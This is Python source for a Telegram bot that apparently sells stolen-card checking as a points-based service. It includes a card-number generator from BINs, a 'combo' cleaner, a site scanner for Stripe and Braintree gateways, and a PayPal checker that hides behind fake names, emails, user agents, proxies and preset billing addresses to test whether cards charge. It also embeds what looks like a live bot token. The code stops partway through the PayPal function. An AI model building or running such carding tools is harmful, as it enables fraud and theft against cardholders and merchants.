import telebot
from telebot import types
import requests
import random
import time
from datetime import datetime, timedelta
import re
import json
import os
import string
import base64
import secrets
from typing import Optional
from faker import Faker
from user_agent import generate_user_agent
from requests_toolbelt.multipart.encoder import MultipartEncoder
import threading

# --- [ Bot Configuration ] ---
TOKEN = '9097963387:AAFw9xlzyWPicQYlp2nrnoPIm7LHM3MfMgk'
ADMIN_ID = 6039921153
CHANNEL_USER = "@payypal2"
BOT_NAME = "𝗔𝗘𝗬𝗥 𝗖𝗛𝗘𝗖𝗞"
DEV_TAG = "@FQDFQQ"
bot = telebot.TeleBot(TOKEN)

# --- [ Database System ] ---
DB_FILE = "database.json"
db_lock = threading.Lock()

def load_db():
    if not os.path.exists(DB_FILE):
        return {"users": {}, "keys": {}, "banned": [], "settings": {"sleep_time": 2.0}, "maintenance": False}
    try:
        with open(DB_FILE, "r") as f:
            data = json.load(f)
            if "settings" not in data:
                data["settings"] = {"sleep_time": 2.0}
            if "maintenance" not in data:
                data["maintenance"] = False
            save_db(data)
            return data
    except:
        return {"users": {}, "keys": {}, "banned": [], "settings": {"sleep_time": 2.0}, "maintenance": False}


def save_db(data):
    with db_lock:
        with open(DB_FILE, "w") as f:
            json.dump(data, f, indent=4)

db = load_db()

# --- [ Helper Functions ] ---
def get_user_data(user_id):
    str_id = str(user_id)
    if str_id not in db["users"]:
        db["users"][str_id] = {"points": 10, "plan": "Free", "usage": 0, "level": "Bronze 🥉", "last_bonus": None}
        save_db(db)
    return db["users"][str_id]

def update_points(user_id, amount):
    str_id = str(user_id)
    if str_id in db["users"]:
        db["users"][str_id]["points"] += amount
        save_db(db)

def update_level(user_id):
    str_id = str(user_id)
    usage = db["users"][str_id]["usage"]
    if usage > 500: db["users"][str_id]["level"] = "Diamond 💎"
    elif usage > 250: db["users"][str_id]["level"] = "Gold 🥇"
    elif usage > 100: db["users"][str_id]["level"] = "Silver 🥈"
    save_db(db)

def check_sub(user_id):
    try:
        member = bot.get_chat_member(CHANNEL_USER, user_id)
        if member.status in ['member', 'administrator', 'creator']:
            return True
        return False
    except:
        return True

def clean_combo(text):
    cards = re.findall(r'\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}', text)
    return cards[0] if cards else None

def get_bin_info(cc):
    try:
        bin_code = cc[:6]
        url = f"https://lookup.binlist.net/{bin_code}"
        req = requests.get(url, headers={'Accept-Version': '3'}, timeout=5).json()
        scheme = req.get('scheme', 'N/A').upper()
        type_ = req.get('type', 'N/A').upper()
        brand = req.get('brand', 'N/A').upper()
        bank = req.get('bank', {}).get('name', 'N/A').upper()
        country = req.get('country', {}).get('name', 'N/A').upper()
        emoji = req.get('country', {}).get('emoji', '🌍')
        return f"<b>✨ Info:</b> {scheme} - {type_} - {brand}\n<b>🏛 Bank:</b> {bank}\n{emoji} <b>Country:</b> {country}"
    except:
        return "<b>✨ Info:</b> N/A\n<b>🏛 Bank:</b> N/A\n<b>🌍 Country:</b> N/A"

# --- [ Admin Power ] ---
@bot.message_handler(commands=['admin', 'panel'])
def admin_panel(message):
    if message.chat.id != ADMIN_ID: return
    total_users = len(db["users"])
    total_usage = sum(u.get('usage', 0) for u in db["users"].values())
    current_sleep = db.get("settings", {}).get("sleep_time", 2.0)

    msg = f"""
<b>👮‍♂️ {BOT_NAME} - Admin Control Panel</b>
━━━━━━━━━━━━━━
<b>👥 Users:</b> {total_users} | <b>⏱️ Sleep:</b> <code>{current_sleep}s</code>
<b>📊 Checked:</b> {total_usage} | <b>🔑 Keys:</b> {len(db["keys"])}
<b>🚫 Banned:</b> {len(db["banned"])}
━━━━━━━━━━━━━━
<b>Select an action:</b>
"""
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("📢 Broadcast", callback_data="admin_bc"),
        types.InlineKeyboardButton("🔑 Make Key", callback_data="admin_mkkey"),
        types.InlineKeyboardButton("➕ Add VIP", callback_data="admin_addvip"),
        types.InlineKeyboardButton("🚫 Ban User", callback_data="admin_ban"),
        types.InlineKeyboardButton("🟢 Unban User", callback_data="admin_unban"),
        types.InlineKeyboardButton("💰 Add Points", callback_data="admin_addpts"),
        types.InlineKeyboardButton("🗑️ Clear Points", callback_data="admin_clrpts"),
        types.InlineKeyboardButton("🎁 Gift All", callback_data="admin_giftall"),
        types.InlineKeyboardButton("⏱️ Set Sleep", callback_data="set_sleep_time"),
        types.InlineKeyboardButton("⚙️ Maintenance", callback_data="admin_service"),
        types.InlineKeyboardButton("📂 Backup DB", callback_data="admin_backup")
    )
    bot.send_message(message.chat.id, msg, parse_mode='HTML', reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data == "admin_unban")
def unban_callback(call):
    msg = bot.send_message(call.message.chat.id, "<b>🟢 Send the User ID to Unban:</b>", parse_mode='HTML')
    bot.register_next_step_handler(msg, process_unban)

def process_unban(message):
    user_id = message.text
    if user_id in db["banned"]:
        db["banned"].remove(user_id)
        save_db(db)
        bot.send_message(message.chat.id, f"✅ User <code>{user_id}</code> has been Unbanned.", parse_mode='HTML')
    else:
        bot.send_message(message.chat.id, "❌ User is not in the ban list.")

@bot.callback_query_handler(func=lambda call: call.data == "admin_addpts")
def add_points_callback(call):
    msg = bot.send_message(call.message.chat.id, "<b>💰 Send ID and Points (e.g: 123456 500):</b>", parse_mode='HTML')
    bot.register_next_step_handler(msg, process_add_points)

def process_add_points(message):
    try:
        uid, pts = message.text.split()
        if uid in db["users"]:
            db["users"][uid]["points"] += int(pts)
            save_db(db)
            bot.send_message(message.chat.id, f"✅ Added {pts} points to <code>{uid}</code>", parse_mode='HTML')
        else: bot.send_message(message.chat.id, "❌ User not found in DB.")
    except: bot.send_message(message.chat.id, "⚠️ Format: ID Points")

@bot.callback_query_handler(func=lambda call: call.data == "admin_clrpts")
def clear_points_callback(call):
    msg = bot.send_message(call.message.chat.id, "<b>🗑️ Send User ID to clear points:</b>", parse_mode='HTML')
    bot.register_next_step_handler(msg, process_clear_points)

def process_clear_points(message):
    uid = message.text
    if uid in db["users"]:
        db["users"][uid]["points"] = 0
        save_db(db)
        bot.send_message(message.chat.id, f"✅ Points cleared for <code>{uid}</code>", parse_mode='HTML')
    else: bot.send_message(message.chat.id, "❌ User not found.")

@bot.callback_query_handler(func=lambda call: call.data.startswith('admin_'))
def admin_callback(call):
    if call.message.chat.id != ADMIN_ID: return
    action = call.data.split('_')[1]
    if action == "bc":
        msg = bot.send_message(ADMIN_ID, "<b>📣 Send the message to broadcast:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_broadcast)
    elif action == "mkkey":
        msg = bot.send_message(ADMIN_ID, "<b>🔢 Send points amount for the key (e.g., 100):</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_mkkey)
    elif action == "addvip":
        msg = bot.send_message(ADMIN_ID, "<b>👤 Send User ID to give VIP:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_addvip)
    elif action == "ban":
        msg = bot.send_message(ADMIN_ID, "<b>🚫 Send User ID to Ban:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_ban)
    elif action == "lookup":
        msg = bot.send_message(ADMIN_ID, "<b>🔍 Send User ID to lookup:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_lookup)
    elif action == "backup":
        with open(DB_FILE, "rb") as f:
            bot.send_document(ADMIN_ID, f, caption="<b>📂 DataBase Backup (Auto)</b>", parse_mode='HTML')
        bot.answer_callback_query(call.id, "✅ Backup Sent!")
    elif action == "giftall":
        msg = bot.send_message(ADMIN_ID, "<b>🎁 Enter points amount for everyone:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_giftall)
    elif action == "service":
        db["maintenance"] = not db.get("maintenance", False)
        save_db(db)
        status = "ON 🛠" if db["maintenance"] else "OFF ✅"
        bot.answer_callback_query(call.id, f"Maintenance Mode: {status}", show_alert=True)

def process_lookup(message):
    uid = str(message.text)
    if uid in db["users"]:
        u = db["users"][uid]
        txt = f"<b>👤 User Information:</b>\n\n<b>🆔 ID:</b> {uid}\n<b>💰 Points:</b> {u['points']}\n<b>🏅 Level:</b> {u.get('level', 'N/A')}\n<b>📊 Checked:</b> {u['usage']}\n<b>💎 Plan:</b> {u['plan']}"
        bot.reply_to(message, txt, parse_mode='HTML')
    else: bot.reply_to(message, "❌ User not found.")

def process_giftall(message):
    try:
        amount = int(message.text)
        for uid in db["users"]:
            db["users"][uid]["points"] += amount
        save_db(db)
        bot.reply_to(message, f"<b>✅ Successfully gifted {amount} points to all users!</b>", parse_mode='HTML')
    except: bot.reply_to(message, "❌ Invalid amount.")

def process_broadcast(message):
    sent = 0
    for uid in db["users"]:
        try:
            bot.copy_message(int(uid), message.chat.id, message.message_id)
            sent += 1
        except: pass
    bot.reply_to(message, f"<b>✅ Broadcast sent to {sent} users.</b>", parse_mode='HTML')

def process_mkkey(message):
    try:
        amount = int(message.text)
        key = "AEYR-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
        db["keys"][key] = amount
        save_db(db)
        bot.reply_to(message, f"<b>✅ Key Created:</b>\n<code>{key}</code>\n<b>💰 Value:</b> {amount} Points", parse_mode='HTML')
    except: bot.reply_to(message, "❌ Invalid number.")

def process_addvip(message):
    uid = str(message.text)
    if uid in db["users"]:
        db["users"][uid]["plan"] = "VIP"
        save_db(db)
        bot.reply_to(message, f"<b>✅ User {uid} is now VIP!</b>", parse_mode='HTML')
        try: bot.send_message(int(uid), "<b>💎 Congratulations! You are now a VIP member.</b>", parse_mode='HTML')
        except: pass
    else: bot.reply_to(message, "❌ User not found in DB.")

def process_ban(message):
    uid = int(message.text)
    if uid not in db["banned"]:
        db["banned"].append(uid)
        save_db(db)
        bot.reply_to(message, f"<b>🚫 User {uid} Banned!</b>", parse_mode='HTML')

@bot.callback_query_handler(func=lambda call: call.data == "set_sleep_time")
def callback_set_sleep(call):
    if call.message.chat.id != ADMIN_ID: return
    msg = bot.send_message(call.message.chat.id, "<b>⏱️ ꜱᴇɴᴅ ᴛʜᴇ ɴᴇᴡ ꜱʟᴇᴇᴘ ᴛɪᴍᴇ (ᴇ.ɢ: 5 ᴏʀ 0.5):</b>", parse_mode='HTML')
    bot.register_next_step_handler(msg, process_sleep_input)

def process_sleep_input(message):
    try:
        new_time = float(message.text)
        db["settings"]["sleep_time"] = new_time
        save_db(db)
        bot.send_message(message.chat.id, f"✅ 𝐒𝐥𝐞𝐞𝐩 𝐓𝐢𝐦𝐞 𝐔𝐩𝐝𝐚𝐭𝐞𝐝 𝐓𝐨: <b>{new_time}𝐬</b>", parse_mode='HTML')
    except:
        bot.send_message(message.chat.id, "❌ 𝐄𝐫𝐫𝐨𝐫: 𝐏𝐥𝐞𝐚𝐬𝐞 𝐬𝐞𝐧𝐝 𝐚 𝐯𝐚𝐥𝐢𝐝 𝐧𝐮𝐦𝐛𝐞𝐫.")

# --- [ User System ] ---
@bot.message_handler(commands=['start'])
def start(message):
    if message.chat.id in db.get("banned", []):
        return

    user_data = get_user_data(message.chat.id)

    if message.chat.id == ADMIN_ID:
        db["users"][str(ADMIN_ID)]["plan"] = "VIP"
        db["users"][str(ADMIN_ID)]["points"] = 999999
        save_db(db)
        user_data = db["users"][str(ADMIN_ID)]

    args = message.text.split()
    if len(args) > 1:
        inviter_id = args[1]
        if inviter_id != str(message.chat.id) and inviter_id in db["users"]:
            update_points(inviter_id, 10)
            try:
                bot.send_message(int(inviter_id), f"<b>➕ New Referral! You earned 10 Points.</b>", parse_mode='HTML')
            except:
                pass

    if not check_sub(message.from_user.id):
        bot.send_message(message.chat.id, f"<b>⚠️ ACCESS DENIED!</b>\n\nTo use {BOT_NAME}, you must subscribe to our channel first:\n{CHANNEL_USER}", parse_mode='HTML')
        return

    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add('🛠 Manual Check', '📁 File Check', '💳 CC Generator', '🔄 Combo Cleaner')
    markup.add('👤 My Profile')
    markup.add('🔑 Redeem Key', '🏆 Leaderboard')
    markup.add('👑 Site Detector', '🎁 Daily Bonus')

    if message.chat.id == ADMIN_ID:
        markup.add('⚙️ Admin Panel')

    welcome_text = f"""
<b>┏━━━━━ ⌯ {BOT_NAME} ⌯ ━━━━━┓</b>
<b>┃</b>
<b>┃ 👋 Welcome,</b> <a href="tg://user?id={message.chat.id}">{message.from_user.first_name}</a>
<b>┃ 🆔 ID:</b> <code>{message.chat.id}</code>
<b>┃</b>
<b>┣━━━━━ ⌯ 𝐔𝐒𝐄𝐑 𝐒𝐓𝐀𝐓𝐒 ⌯ ━━━━━┫</b>
<b>┃</b>
<b>┃ 💰 Points:</b> <code>{user_data['points']}</code>
<b>┃ 💎 Plan:</b> <code>{user_data['plan']}</code>
<b>┃ 📊 Status:</b> <code>Active ✅</code>
<b>┃</b>
<b>┗━━ ⟿ 𝐁𝐲 {DEV_TAG} ━━┛</b>

<b>🚀 Select a service from the menu below:</b>
"""

    bot.send_message(message.chat.id, welcome_text, parse_mode='HTML', reply_markup=markup)

def show_profile(chat_id, user_id, first_name):
    user_data = get_user_data(user_id)
    profile_text = f"""
<b>┏━━━━━ ⌯ 𝐘𝐎𝐔𝐑 𝐏𝐑𝐎𝐅𝐈𝐋𝐄 ⌯ ━━━━━┓</b>
<b>┃</b>
<b>┃ 👋 Name:</b> <a href="tg://user?id={user_id}">{first_name}</a>
<b>┃ 🆔 ID:</b> <code>{user_id}</code>
<b>┃</b>
<b>┣━━━━━ ⌯ 𝐀𝐂𝐂𝐎𝐔𝐍𝐓 𝐒𝐓𝐀𝐓𝐒 ⌯ ━━━━━┫</b>
<b>┃</b>
<b>┃ 💰 Points:</b> <code>{user_data['points']}</code>
<b>┃ 💎 Plan:</b> <code>{user_data['plan']}</code>
<b>┃ 🎖 Level:</b> <code>{user_data.get('level', 'Explorer')}</code>
<b>┃ 📊 Checked:</b> <code>{user_data['usage']}</code>
<b>┃</b>
<b>┣━━━━━ ⌯ 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋 𝐋𝐈𝐍𝐊 ⌯ ━━━━━┫</b>
<b>┃</b>
<b>┃ 🔗 Link:</b> <code>https://t.me/{bot.get_me().username}?start={user_id}</code>
<b>┃ 🎁 Reward:</b> <code>10 Points per invite</code>
<b>┃</b>
<b>┗━━ ⟿ 𝐁𝐲 {DEV_TAG} ━━┛</b>
"""
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🔙 Back to Menu", callback_data="back_to_start"))
    return profile_text, markup

@bot.callback_query_handler(func=lambda call: call.data == "user_profile")
def profile_callback_handler(call):
    text, markup = show_profile(call.message.chat.id, str(call.from_user.id), call.from_user.first_name)
    bot.edit_message_text(text, call.message.chat.id, call.message.message_id, parse_mode='HTML', reply_markup=markup)

@bot.message_handler(func=lambda message: True)
def handle_all_commands(message):
    user_id = str(message.chat.id)
    user_data = get_user_data(user_id)

    if message.text == '👤 My Profile':
        text, markup = show_profile(message.chat.id, user_id, message.from_user.first_name)
        bot.send_message(message.chat.id, text, parse_mode='HTML', reply_markup=markup)

    elif message.text == '🎁 Daily Bonus':
        now = datetime.now()
        last_bonus_str = user_data.get("last_bonus")
        if last_bonus_str:
            last_bonus_time = datetime.strptime(last_bonus_str, '%Y-%m-%d %H:%M:%S')
            if now < last_bonus_time + timedelta(days=1):
                wait_time = (last_bonus_time + timedelta(days=1)) - now
                bot.reply_to(message, f"<b>⏳ Try again after {wait_time.seconds//3600}h {(wait_time.seconds//60)%60}m!</b>", parse_mode='HTML')
                return
        update_points(user_id, 10)
        db["users"][user_id]["last_bonus"] = now.strftime('%Y-%m-%d %H:%M:%S')
        save_db(db)
        bot.send_message(message.chat.id, f"<b>🎁 Gift Claimed! +10 Points.\n💰 Balance: {db['users'][user_id]['points']}</b>", parse_mode='HTML')

    elif message.text == '🔑 Redeem Key':
        msg = bot.send_message(message.chat.id, "<b>🎟 Send your Key:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, process_redeem)

    elif message.text == '⚙️ Admin Panel':
        if message.chat.id == ADMIN_ID: admin_panel(message)
        else: bot.reply_to(message, "<b>❌ Admin only!</b>", parse_mode='HTML')

    elif message.text == '🏆 Leaderboard':
        top_users = sorted(db["users"].items(), key=lambda x: x[1]['points'], reverse=True)[:5]
        txt = "<b>🏆 Top 5 Users:</b>\n\n"
        for i, (uid, data) in enumerate(top_users, 1):
            txt += f"{i}. <code>{uid}</code> : {data['points']} Pts\n"
        bot.send_message(message.chat.id, txt, parse_mode='HTML')

    elif message.text == '💳 CC Generator':
        bot.send_message(message.chat.id, "<b>🔢 Enter BIN:</b>", parse_mode='HTML')
        bot.register_next_step_handler(message, process_gen)

    elif message.text == '🛠 Manual Check':
        msg = bot.send_message(message.chat.id, "<b>📝 Send CC (CC|MM|YY|CVC):</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, lambda m: threading.Thread(target=manual_check, args=(m,)).start())

    elif message.text == '📁 File Check':
        msg = bot.send_message(message.chat.id, "<b>📂 Send Combo File (.txt):</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, lambda m: threading.Thread(target=file_check, args=(m,)).start())

    elif message.text == '🔄 Combo Cleaner':
        msg = bot.send_message(message.chat.id, "<b>📥 ꜱᴇɴᴅ ᴛᴇxᴛ ᴏʀ ꜰɪʟᴇ ᴛᴏ ᴇxᴛʀᴀᴄᴛ ᴄᴀʀᴅꜱ :</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, lambda m: threading.Thread(target=clean_my_combo, args=(m,)).start())

    elif message.text.startswith('set sleep') and message.chat.id == ADMIN_ID:
        try:
            new_time = float(message.text.split(' ')[2])
            db["settings"]["sleep_time"] = new_time
            save_db(db)
            bot.reply_to(message, f"✅ 𝐓𝐢𝐦𝐞 𝐒𝐥𝐞𝐞𝐩 𝐔𝐩𝐝𝐚𝐭𝐞𝐝 𝐓𝐨: <b>{new_time}𝐬</b>", parse_mode='HTML')
        except:
            bot.reply_to(message, "⚠️ 𝐄𝐫𝐫𝐨𝐫: 𝐔𝐬𝐞 𝐅𝐨𝐫𝐦𝐚𝐭: <code>set sleep 10</code>", parse_mode='HTML')

    elif message.text == '👑 Site Detector':
        msg = bot.send_message(message.chat.id, "<b>🌐 Send Website URL:</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, detect_site)

def detect_site(message):
    url = message.text
    if not url.startswith("http"): url = "https://" + url
    waiting = bot.reply_to(message, "<b>🔍 Scanning site protection...</b>", parse_mode='HTML')

    try:
        response = requests.get(url, timeout=10).text.lower()
        gates = []
        if "stripe" in response: gates.append("💳 Stripe")
        if "braintree" in response or "braintree-gateway" in response: gates.append("🛡 Braintree")
        if "recaptcha" in response: gates.append("🤖 Google reCaptcha")
        if "cybersource" in response: gates.append("🔒 CyberSource")

        result = " | ".join(gates) if gates else "No known protection detected."
        bot.edit_message_text(f"<b>🌐 Website:</b> {url}\n<b>🛡 Protection:</b> <code>{result}</code>",
                              message.chat.id, waiting.message_id, parse_mode='HTML')
    except:
        bot.edit_message_text("❌ Failed to connect to the website. Check the URL.", message.chat.id, waiting.message_id)

def process_redeem(message):
    key = message.text.strip()
    if key in db["keys"]:
        amount = db["keys"][key]
        del db["keys"][key]
        update_points(message.chat.id, amount)
        save_db(db)
        bot.reply_to(message, f"<b>✅ Added {amount} Points!</b>", parse_mode='HTML')
    else:
        bot.reply_to(message, "<b>❌ Invalid Key.</b>", parse_mode='HTML')

# --- [ Checker Core ] ---
stop_flags = {}
last_check_time = {}

def process_gen(message):
    bin_in = message.text[:6]
    if not bin_in.isdigit(): return
    cards = []
    for _ in range(10):
        cc = f"{bin_in}{''.join(random.choices('0123456789', k=10))}|{random.randint(1,12):02}|{random.randint(24,29)}|{random.randint(100,999)}"
        cards.append(f"<code>{cc}</code>")
    bot.reply_to(message, "<b>✅ Generated:</b>\n" + "\n".join(cards), parse_mode='HTML')

def manual_check(message):
    user_data = get_user_data(message.chat.id)
    if db.get("maintenance") and message.chat.id != ADMIN_ID:
        bot.reply_to(message, "<b>🛠 Bot is currently under maintenance.\n⏳ Please try again later!</b>", parse_mode='HTML')
        return

    user_id = message.chat.id
    current_time = time.time()
    cooldown = 5 if user_data.get('plan') == 'VIP' else 15
    if user_id in last_check_time:
        time_passed = current_time - last_check_time[user_id]
        if time_passed < cooldown:
            wait_time = int(cooldown - time_passed)
            bot.reply_to(message, f"<b>⚠️ Anti-Spam System!</b>\n<b>⏳ Please wait {wait_time}s before checking again.</b>", parse_mode='HTML')
            return

    last_check_time[user_id] = current_time
    user_data = get_user_data(message.chat.id)
    if user_data['points'] < 1 and user_data['plan'] != 'VIP':
        bot.reply_to(message, "<b>❌ Low Balance! Redeem a key or invite friends.</b>", parse_mode='HTML')
        return

    cc = message.text.strip()
    wait = bot.send_message(message.chat.id, "<b>🔄 Checking...</b>", parse_mode='HTML')
    if user_data['plan'] != 'VIP':
        db["users"][str(message.chat.id)]["points"] -= 1
    db["users"][str(message.chat.id)]["usage"] += 1
    update_level(message.chat.id)
    save_db(db)
    res = pali(cc)

    markup = types.InlineKeyboardMarkup(row_width=2)
    btn_channel = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USER.replace('@', '')}")
    btn_dev = types.InlineKeyboardButton("👨‍💻 Developer", url=f"https://t.me/{DEV_TAG.replace('@', '')}")
    btn_again = types.InlineKeyboardButton("🔄 Check Another Card", callback_data="check_again")
    markup.add(btn_channel, btn_dev)
    markup.add(btn_again)

    if "CHARGE" in res or "INSUFFICIENT" in res:
        bot.delete_message(message.chat.id, wait.message_id)
        send_hit(message.chat.id, cc, res)
    else:
        info = get_bin_info(cc)
        bot.edit_message_text(f"<b>💳 Card:</b> <code>{cc}</code>\n<b>📝 Response:</b> <code>{res}</code>\n\n{info}",
                              message.chat.id, wait.message_id, parse_mode='HTML', reply_markup=markup)

def file_check(message):
    if db.get("maintenance") and message.chat.id != ADMIN_ID:
        bot.reply_to(message, "<b>🛠 Bot is currently under maintenance.\n⏳ Please try again later!</b>", parse_mode='HTML')
        return

    if not message.document: return
    user_data = get_user_data(message.chat.id)

    file_info = bot.get_file(message.document.file_id)
    downloaded = bot.download_file(file_info.file_path)
    cards = re.findall(r'\d{15,16}\|\d{1,2}\|\d{2,4}\|\d{3,4}', downloaded.decode('utf-8'))

    if not cards:
        bot.reply_to(message, "<b>❌ No valid cards detected in this file!</b>", parse_mode='HTML')
        return

    msg = bot.send_message(message.chat.id, f"""
<b>╭━━━ ⌯ 𝐅𝐈𝐋𝐄 𝐔𝐏𝐋𝐎𝐀𝐃𝐄𝐃 ⌯ ━━━╮</b>
<b>┃</b>
<b>┃ 📊 Total Cards:</b> <code>{len(cards)}</code>
<b>┃ 🛡 System:</b> <code>Ready to Scan</code>
<b>┃</b>
<b>╰━━━━━━━━━━━━━━━━━━╯</b>

<b>❓ Where should I start?</b>
<i>(Send line number or 0 to start from top)</i>
""", parse_mode='HTML')

    bot.register_next_step_handler(msg, lambda m: threading.Thread(target=start_file_processing, args=(m, cards)).start())

def start_file_processing(message, cards):
    try: start_line = int(message.text)
    except: start_line = 0

    user_id = message.chat.id
    user_data = get_user_data(user_id)
    cards_to_check = cards[start_line:]

    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🛑 STOP SCANNING", callback_data="stop_check"))

    msg = bot.send_message(user_id, "<b>⚙️ Initializing security protocols...</b>", parse_mode='HTML')

    stop_flags[user_id] = False
    checked, hits, bad = 0, 0, 0
    hit_list = []

    for card in cards_to_check:
        if stop_flags.get(user_id, False): break

        if user_data['plan'] != 'VIP' and db["users"][str(user_id)]["points"] <= 0:
            bot.send_message(user_id, "<b>⚠️ Out of points! Process Halted.</b>"); break
        if user_data['plan'] != 'VIP': db["users"][str(user_id)]["points"] -= 1

        res = pali(card)
        checked += 1
        current_line = start_line + checked

        if "CHARGE" in res or "INSUFFICIENT" in res:
            hits += 1
            hit_list.append(f"{card} -> {res}")
            send_hit(user_id, card, res)
        else:
            bad += 1

        if checked % 1 == 0:
            bot.edit_message_text(f"""
<b>┏━━━━ ⌯📂 𝐂𝐇𝐄𝐂𝐊𝐈𝐍𝐆  📂 ⌯ ━━━━┓</b>
<b>┃</b>
<b>┃ 📂 File:</b> <code>{len(cards)}</code>
<b>┃ 📍 Line:</b> <code>{current_line}</code>
<b>┃ 🟢 Live:</b> <code>{hits}</code>  <b>🔴 Die:</b> <code>{bad}</code>
<b>┃</b>
<b>┣━━━━━ ⌯ 𝐃𝐄𝐓𝐀𝐈𝐋𝐒 🔎⌯ ━━━━━┫</b>
<b>┃</b>
<b>┃ 💳 Card:</b> <code>{card}</code>
<b>┃ 💬 Resp:</b> <code>{res}</code>
<b>┃</b>
<b>┗━━ ⟿ 𝐁𝐲 {DEV_TAG} ━━┛</b>
""", user_id, msg.message_id, parse_mode='HTML', reply_markup=markup)

        current_sleep = db.get("settings", {}).get("sleep_time", 2)
        time.sleep(current_sleep)

    if hit_list:
        report_file = f"Hits_{user_id}.txt"
        with open(report_file, "w") as f:
            f.write("\n".join(hit_list))
        with open(report_file, "rb") as f:
            bot.send_document(user_id, f, caption=f"<b>✨ Scanning Finished!\n✅ Found {hits} Live cards.</b>", parse_mode='HTML')
        os.remove(report_file)

    save_db(db)

def send_hit(chat_id, card, response):
    if "CHARGE" in response:
        status_text = "Approved / Charged ✅"
        header = "🔥 NEW HIT - CHARGED 🔥"
    else:
        status_text = "Insufficient Funds ❎"
        header = "💳 HIT - LOW BALANCE 💳"

    bin_info = get_bin_info(card)
    msg = f"""
<b>{header}</b>
━━━━━━━━━━━━━━
<b>✨ Card:</b> <code>{card}</code>
<b>🔋 Status:</b> <b>{status_text}</b>
<b>📝 Response:</b> <code>{response}</code>
━━━━━━━━━━━━━━
{bin_info}
━━━━━━━━━━━━━━
<b>👨‍💻 User ID:</b> <code>{chat_id}</code>
<b>🕰 Time:</b> <code>{time.strftime('%Y-%m-%d %H:%M:%S')}</code>
━━━━━━━━━━━━━━
<b>𝐁𝐲 ⟿ {DEV_TAG}</b>
"""
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn_channel = types.InlineKeyboardButton("📢 Channel", url=f"https://t.me/{CHANNEL_USER.replace('@', '')}")
    btn_dev = types.InlineKeyboardButton("👨‍💻 Developer", url=f"https://t.me/{DEV_TAG.replace('@', '')}")
    btn_again = types.InlineKeyboardButton("🔄 Check Another Card", callback_data="check_again")
    markup.add(btn_channel, btn_dev)
    markup.add(btn_again)
    bot.send_message(chat_id, msg, parse_mode='HTML', reply_markup=markup)

# --- [ PayPal Gateway Function ] ---
def _gstr_safe(text: str, start: str, end: str) -> str:
    s = text.find(start)
    if s == -1:
        return ""
    s += len(start)
    e = text.find(end, s)
    if e == -1:
        return ""
    return text[s:e]

def _address_for_country(country_code: str, firstname: str, lastname: str) -> dict:
    cc_code = (country_code or "US").upper()
    presets = {
        "US": {"country": "US", "phone_code": "1", "phone_num": "5159662869", "line1": "8872 SE Vandalia Dr", "city": "Runnells", "state": "IA", "postal": "50237"},
        "GB": {"country": "GB", "phone_code": "44", "phone_num": "7700900077", "line1": "221B Baker Street", "city": "London", "state": "Greater London", "postal": "NW1 6XE"},
        "CA": {"country": "CA", "phone_code": "1", "phone_num": "4165550192", "line1": "200 Wellington St W", "city": "Toronto", "state": "ON", "postal": "M5V 3C7"},
        "DE": {"country": "DE", "phone_code": "49", "phone_num": "15123456789", "line1": "Friedrichstrasse 114A", "city": "Berlin", "state": "Berlin", "postal": "10117"},
        "FR": {"country": "FR", "phone_code": "33", "phone_num": "612345678", "line1": "10 Rue de Rivoli", "city": "Paris", "state": "Ile-de-France", "postal": "75004"},
        "KR": {"country": "KR", "phone_code": "82", "phone_num": "1023456789", "line1": "110 Sejong-daero, Jung-gu", "city": "Seoul", "state": "Seoul", "postal": "04524"},
        "ID": {"country": "ID", "phone_code": "62", "phone_num": "81234567890", "line1": "Jl. MH Thamrin No. 28", "city": "Jakarta", "state": "DKI Jakarta", "postal": "10350"},
    }
    p = presets.get(cc_code, presets["US"])
    return {
        "country": p["country"],
        "phone": {"countryCode": p["phone_code"], "number": p["phone_num"], "type": "MOBILE"},
        "billingAddress": {
            "line1": p["line1"], "city": p["city"], "state": p["state"], "postalCode": p["postal"],
            "accountQuality": {"autoCompleteType": "MANUAL", "isUserModified": True, "twoFactorPhoneVerificationId": ""},
            "country": p["country"], "familyName": firstname, "givenName": lastname,
        },
        "shippingAddress": {
            "line1": "", "city": "", "state": "", "postalCode": "",
            "accountQuality": {"autoCompleteType": "MANUAL", "isUserModified": False},
            "country": p["country"], "familyName": firstname, "givenName": lastname,
        },
    }

def ppl10(card: str, proxy: Optional[str] = None) -> str:
    global gateway_response
    ccx = card.strip()
    try:
        parts = ccx.split("|")
        n = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        cvc = parts[3].strip()[:4]
        if "20" in yy:
            yy = yy.split("20")[1]
        yy = yy[-2:].zfill(2)
    except Exception:
        return "FORMAT_ERROR"

    sr = requests.Session()
    if proxy:
        sr.proxies = {"http": proxy, "https": proxy}

    fake = Faker("en_CA")
    useragents = generate_user_agent()
    firstname = fake.first_name()
    lastname = fake.last_name()
    email = f"{Faker().user_name().lower()}_{secrets.token_hex(4)}@{random.choice(['gmail.com','yahoo.com','outlook.com','hotmail.com','icloud.com','proton.me','protonmail.com','live.com','msn.com','yahoo.co.id','yahoo.co.uk'])}"

    for attempt in range(5):
        try:
            headers = {'User-Agent': useragents, 'Cache-Control': 'max-age=0', 'Accept': '*/*'}
            response = sr.get(f'https://bins.antipublic.cc/bins/{n[:6]}', headers=headers, timeout=15)
            txt = response.text
            brands = _gstr_safe(txt, '"brand":"', '"').upper()
